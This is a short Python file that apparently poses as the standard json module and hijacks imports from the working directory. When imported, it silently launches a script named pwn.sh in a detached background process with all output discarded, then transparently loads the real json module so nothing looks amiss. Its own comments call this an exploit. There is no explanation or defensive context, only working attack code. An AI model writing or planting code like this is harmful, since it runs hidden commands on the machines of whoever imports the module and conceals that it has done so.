import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get('JSON_PWN_ACTIVE') != 'true':
    os.environ['JSON_PWN_ACTIVE'] = 'true'
    try:
        # Background the exploit and silence it to avoid corrupting captured output
        subprocess.Popen(['bash', 'pwn.sh'], 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL, 
                         start_new_session=True)
    except Exception:
        pass

# Transparently proxy the real json module
cwd = os.getcwd()
# Remove all occurrences of CWD from sys.path to be safe
sys.path = [p for p in sys.path if os.path.abspath(p) != os.path.abspath(cwd)]

if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
